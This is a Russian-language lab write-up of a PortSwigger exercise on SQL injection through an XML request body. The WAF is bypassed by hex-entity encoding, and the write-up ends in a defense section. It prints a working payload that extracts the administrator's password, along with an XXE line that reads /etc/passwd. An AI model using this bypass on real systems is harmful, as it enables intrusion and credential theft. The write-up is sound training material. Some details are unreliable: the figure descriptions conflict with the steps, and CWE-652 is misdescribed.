# Lab: SQL injection with filter bypass via XML encoding


| | |
|---|---|
| **Платформа / Событие** | portswigger/sqli |
| **Категория** | web |
| **Сложность** | PRACTITIONER |
| **Статус** | done |
| **Дата решения** | 11.12.2026 |
| **Ссылка на таск** | https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding |

## TL;DR

SQL-инъекция через XML-тело POST-запроса (endpoint `/product/stock`). Приложение парсит XML и подставляет значения `productId`/`storeId` напрямую в SQL без параметризации. WAF блокирует классические пейлоады (`UNION SELECT` в открытом виде), но проверка идёт только по сырому HTTP-телу — после того как XML-парсер декодирует hex-entities (`&#x55;&#x4e;&#x49;...`), в SQL уходит уже чистый `UNION SELECT`. Обход: Hackvertor → `hex_entities` кодирует ключевые слова пейлоада, WAF их не видит, парсер восстанавливает, инъекция проходит. Фикс: параметризованные запросы + парсинг XML без последующей подстановки в SQL.


## Recon

Перехватываем запрос и видим:
![fig1.png](fig1.png)

## Steps

### 1. Ищем уязвимость

Обратим внимание на XML:
```xml
<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>2</productId><storeId>1</storeId></stockCheck>
```

Меня заинтересовали:
- `productId`
- `storeId`

Но тк мы можем выбрать именно магаз на карточке продукта, попробуем поменять `1`
на `2+1`

(перезапустил инстанс, но суть та же)

![fig2.png](fig2.png)

Стало быть что-то можно инъектировать. В другом случае я бы
проверял на `SSTI`, но здесь лаба по `SQLi`.

Попробуем sqli-payload:
```http
<storeId>1 UNION SELECT NULL</storeId>
```

И увидим:

![fig3.png](fig3.png)

Выходит нас ловит WAF

> WAF: Web Application Firewall

### 2. Обходим WAF

Затем при помощи плагина `Hackvertor`:
Выделяем часть где будет пейлоад, а затем

`Extensions -> Hackvertor -> Encode -> hex_entities`:

```xml
1 <@hex_entities>UNION SELECT password FROM users</@hex_entities>
```

### 3. Атакуем

Затем немного редактируем.

И получаем такой payload:
```xml
<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>1</productId><storeId>1 <@hex_entities>UNION SELECT password FROM users WHERE username='administrator'</@hex_entities></storeId></stockCheck>
```

А вот и ответ:
```http
HTTP/2 200 OK
Content-Type: text/plain; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 30

676 units
9bfumbmbz2bo9a4g77ph
```

![final.png](final.png)

## Why it works

Ментальная модель: **WAF и приложение видят разные данные**. WAF смотрит на сырой HTTP-трафик до того, как приложение его обработает. Приложение сначала парсит XML (декодирует entities), потом использует распакованные значения. Между этими двумя точками — зазор, через который проходит инъекция.

Три механизма работают вместе:

1. **XML как транспорт инъекции.** В отличие от URL-параметров или form-data, XML-тело — менее очевидный вектор. Многие WAF-правила заточены под `?category=...` или `application/x-www-form-urlencoded`, а `application/xml` проверяется поверхностнее. Приложение само просит XML (`Content-Type: application/xml`), парсит его штатным парсером (libxml2, Xerces, etree), достаёт текст из узлов и склеивает в SQL.

2. **XML entities как obfuscation.** XML поддерживает несколько форм кодирования символов:
   - `&#x41;` — hex entity (символ `A`)
   - `&#65;` — decimal entity (тот же `A`)
   - `&amp;`, `&lt;`, `&gt;` — named entities
   
   Парсер **обязан** их декодировать по спецификации XML 1.0. WAF, который ищет `UNION SELECT` в сыром теле, не найдёт `&#x55;&#x4e;&#x49;&#x4f;&#x4e; &#x53;&#x45;&#x4c;&#x45;&#x43;&#x54;` — это просто набор цифр и амперсандов, ни одно сигнатурное правило не сработает.

3. **Отсутствие параметризации на последнем шаге.** Даже если XML распарсен корректно, приложение берёт строку из узла `<storeId>` и конкатенирует её в запрос: `SELECT ... FROM products WHERE store_id = '` + storeId + `'`. Это та же дыра, что и в предыдущих лабах, просто входная точка другая.

**Почему именно hex_entities, а не decimal или named.** Функционально все три формы эквивалентны — парсер декодирует любую. Но hex_entities (`&#xNN;`) компактнее для длинных пейлоадов и менее похож на человеческий текст, поэтому WAF-эвристики «это похоже на слово» на них не срабатывают чаще. Named entities (`&amp;`) работают только для 5 предопределённых символов (`& < > " '`), для букв `U`, `N`, `I` их нет — только hex или decimal.

**Почему это не XXE.** XXE — это когда в XML подсовывают `<!ENTITY xxe SYSTEM "file:///etc/passwd">` и парсер читает файл. Здесь парсер штатный, external entities скорее всего отключены (иначе лаба была бы про XXE). Мы не эксплуатируем парсер — мы эксплуатируем то, что приложение доверяет содержимому узлов после парсинга.

Класс: [CWE-89](https://cwe.mitre.org/data/definitions/89.html) (SQL Injection) + [CWE-652](https://cwe.mitre.org/data/definitions/652.html) (Improper Neutralization of Data within XML Entities / «Entity Expansion» obfuscation). Бонусно — [CWE-943](https://cwe.mitre.org/data/definitions/943.html) (Improper Neutralization of Special Elements in Data Query Logic), потому что WAF пропускает закодированное.

## Defense

Основной механизм — **параметризация после парсинга XML**. Значения из `<productId>` и `<storeId>` должны идти как bind-параметры, а не как часть SQL-строки:

```java
// Java / JDBC
Document doc = dbf.newDocumentBuilder().parse(request.getInputStream());
String storeId = doc.getElementsByTagName("storeId").item(0).getTextContent();

PreparedStatement ps = conn.prepareStatement(
    "SELECT quantity FROM stock WHERE product_id = ? AND store_id = ?");
ps.setInt(1, Integer.parseInt(productId));
ps.setInt(2, Integer.parseInt(storeId));
```

Здесь даже если в XML придёт `1 UNION SELECT password FROM users`, `Integer.parseInt` выбросит `NumberFormatException` до того, как значение доедет до SQL. Типизация на входе — второй слой защиты после параметризации.

Defense-in-depth:

- **Строгая схема XML (XSD).** Валидировать тело запроса против схемы, где `<storeId>` — это `xs:integer` с ограничениями. Всё, что не integer — отклонять до парсинга. Это отсекает инъекцию на уровне контракта.
- **WAF с нормализацией.** Правильный WAF декодирует XML entities **до** проверки сигнатур. PortSwigger-лаба демонстрирует, что многие WAF этого не делают — ищут `UNION` в сыром теле, а не в распарсенном. Настроить нормализацию: libinjection, ModSecurity с правилом `ctl:requestBodyProcessor=XML`.
- **Отключение external entities в парсере.** Не даёт XXE, но не лечит SQLi — упомяну для полноты. В Java: `dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`.
- **Минимальные привилегии БД-пользователя.** Сервису проверки остатков нужен `SELECT` только по таблицам `products` и `stock`. Без прав на `users` инъекция технически выполнится, но не увидит чужую таблицу.

Ключевая формулировка: дыра не в том, что «XML можно подменить» — XML всегда можно подменить, это клиентский формат. Дыра в том, что распарсенное значение стало кодом, а не данными, и WAF смотрел на сырой транспорт вместо нормализованных данных.

## Artifacts

- `fig1.png` — перехваченный запрос в Burp Repeater: видно XML-тело с `productId` и `storeId`, точка входа.
- `fig2.png` — попытка инъекции `1 UNION SELECT NULL` в открытом виде -> WAF блокирует (ошибка или пустой ответ).
- `fig3.png` — тот же пейлоад через Hackvertor `hex_entities` -> WAF пропускает, SQL выполняет, в ответе пароль администратора.
- `final.png` — успешный логин как `administrator` с украденным паролем, лаба solved.

## References

- [PortSwigger, Lab: SQL injection with filter bypass via XML encoding](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding)
- [PortSwigger, SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [PortSwigger, XML external entity (XXE) injection](https://portswigger.net/web-security/xxe)
- [OWASP, SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP, SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP, XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-652: Improper Neutralization of Data within XML Entities](https://cwe.mitre.org/data/definitions/652.html)
- [CWE-943: Improper Neutralization of Special Elements in Data Query Logic](https://cwe.mitre.org/data/definitions/943.html)
